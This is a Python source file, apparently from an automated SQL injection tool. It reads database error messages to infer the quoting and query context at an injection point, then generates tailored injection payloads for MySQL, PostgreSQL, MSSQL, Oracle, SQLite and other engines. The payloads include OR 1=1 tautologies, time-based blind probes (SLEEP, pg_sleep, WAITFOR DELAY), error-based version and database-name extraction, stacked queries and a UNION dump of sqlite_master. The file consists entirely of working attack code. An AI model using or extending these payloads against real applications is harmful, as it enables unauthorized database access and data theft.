"""
sqlo/payloads/grammar.py — контекстно-aware генерация пейлоадов.

Перенос GrammarGenerator из sqli_orchestrator.py (без сокращений) +
улучшение п.11: добавлены ветки double-quote / numeric / bracket-quoted
(MS Access/MySQL ANSI mode), и расширение набора для sqlite UNION.
"""
from __future__ import annotations

import re
from typing import Dict, List

from sqlo.payloads.detect import DETECT_PAYLOADS


class GrammarGenerator:
    """Парсит error-сообщения и строит пейлоады под грамматику точки
    инъекции (кавычки, скобки, WHERE/ORDER BY)."""

    QUOTE_HINTS = [
        (r"unclosed quotation mark", "single"),
        (r"near ['\"]([^'\"]*)['\"] at position (\d+)", "single"),
        (r"syntax error at or near", "single"),
        (r"you have an error in your sql syntax.*near ['\"]([^'\"]+)",
         "single"),
        (r"missing (?:right|closing) parenthesis", "paren"),
        (r"ORA-00936", "missing_expr"),
        # --- improved (п.11): дополнительные подсказки грамматики ---
        (r"unclosed quotation identifier", "double"),      # mssql "..."
        (r"(?:mysql).*near '[^']*\"", "mixed_quote"),
        (r"sqlite_error.*unrecognized token", "numeric"),
        (r"\[\w+\].*(?:not a valid name|identifier)", "bracket"),  # access
        (r"invalid number", "numeric"),                     # ORA-01722
    ]

    @classmethod
    def analyze_context(cls, error_text: str) -> Dict:
        ctx = {"quote": "unknown", "near": "", "context": "unknown"}
        if not error_text:
            return ctx
        low = error_text.lower()
        for pattern, hint in cls.QUOTE_HINTS:
            m = re.search(pattern, low)
            if m:
                ctx["quote"] = hint
                if m.groups() and m.group(1):
                    ctx["near"] = m.group(1)[:60]
                break
        if "order by" in low or "orderby" in low:
            ctx["context"] = "order_by"
        elif "group by" in low:
            ctx["context"] = "group_by"
        elif "having" in low:
            ctx["context"] = "having"
        elif "insert" in low:
            ctx["context"] = "insert"
        elif "update" in low:
            ctx["context"] = "update"          # improved
        elif "delete" in low:
            ctx["context"] = "delete"          # improved
        elif "where" in low:
            ctx["context"] = "where"
        return ctx

    @classmethod
    def generate(cls, dbms: str, ctx: Dict, count: int = 12) -> List[str]:
        quote_kind = ctx.get("quote", "unknown")
        payloads: List[str] = []
        context = ctx.get("context", "unknown")
        near = ctx.get("near", "")

        # базовая кавычка по типу подсказки (improved: double/bracket/numeric)
        if quote_kind == "single":
            q = "'"
        elif quote_kind == "double":
            q = '"'
        elif quote_kind == "numeric":
            q = ""
        elif quote_kind == "bracket":
            q = "]"
        else:
            q = "'"

        def add(p: str):
            if p not in payloads:
                payloads.append(p)

        if context == "order_by":
            add("(SELECT CASE WHEN (1=1) THEN 1 ELSE 1/0 END)")
            add(" 1 RLIKE (SELECT 0x41)")
            if dbms == "postgresql":
                add(", (SELECT 1)")
            if dbms == "mssql":
                add(", (SELECT IIF(1=1,1,1/0))")
            if dbms == "oracle":
                add(", (SELECT 1 FROM DUAL)")
            if dbms == "mysql":
                add(q + ", (SELECT IF(1=1,1,RAND(9999)))")  # improved
            return payloads[:count]

        if context in ("where", "unknown", "having", "insert",
                       "update", "delete"):                      # improved
            add(f"{q} OR 1=1-- -")
            add(f"{q}' OR '1'='1-- -")
            add(f'{q}" OR "1"="1-- -')   # improved: double-quote closure
            add(f"{q} AND 1=1-- -")
            add(f"{q} AND 1=2-- -")
            add(f"{q}) OR (1=1-- -")     # improved: paren-wrapped value
            if dbms in ("mysql", "mariadb"):
                add(f"{q} OR SLEEP(3)-- -")
                add(f"{q} AND (SELECT 1 FROM (SELECT SLEEP(3))a)-- -")
                add(f"{q} OR EXTRACTVALUE(1,CONCAT(0x7e,@@version))-- -")
            if dbms == "postgresql":
                add(f"{q}; SELECT pg_sleep(3)--")
                add(f"{q} AND 1=(SELECT 1 FROM pg_sleep(3))--")
                add(f"{q}; SELECT CAST((SELECT current_database()) AS INT)--")
            if dbms == "mssql":
                add(f"{q}; WAITFOR DELAY '0:0:3'--")
                add(f"{q}; IF(1=1) WAITFOR DELAY '0:0:3'--")
            if dbms == "oracle":
                add(f"{q} AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',3)--")
                add(f"{q} AND 1=UTL_INADDR.GET_HOST_ADDRESS('x')--")
            if dbms == "sqlite":
                add(f"{q} AND 1=LIKE('ABC',UPPER(HEX(RANDOMBLOB(1000000))))--")
                # improved: sqlite union-based схема
                add(f"{q} UNION SELECT name,NULL FROM sqlite_master-- -")
            if dbms == "db2":
                add(f"{q} AND 1=(SELECT COUNT(*) FROM SYSIBM.SYSTABLES)--")
            if dbms == "snowflake":
                add(f"{q} AND SYSTEM$WAIT(3) IS NOT NULL--")
            if dbms == "clickhouse":
                add(f"{q} AND sleep(3)--")
            if dbms == "hsqldb":
                add(f"{q}; CALL SLEEP(3)--")
            if dbms == "sybase":
                add(f"{q}; WAITFOR DELAY '0:0:3'--")

        if quote_kind == "paren":
            add(")) OR 1=1-- -")
            add(")) AND 1=1-- -")
            add("') OR ('1'='1")          # improved: закрытие скобки+кавычки
        if near:
            add(f"{q} OR 1=1-- -".replace(" ", "/**/"))

        for b in DETECT_PAYLOADS.get(dbms, []):
            if len(payloads) >= count:
                break
            add(b)
        return payloads[:max(count, len(payloads))]
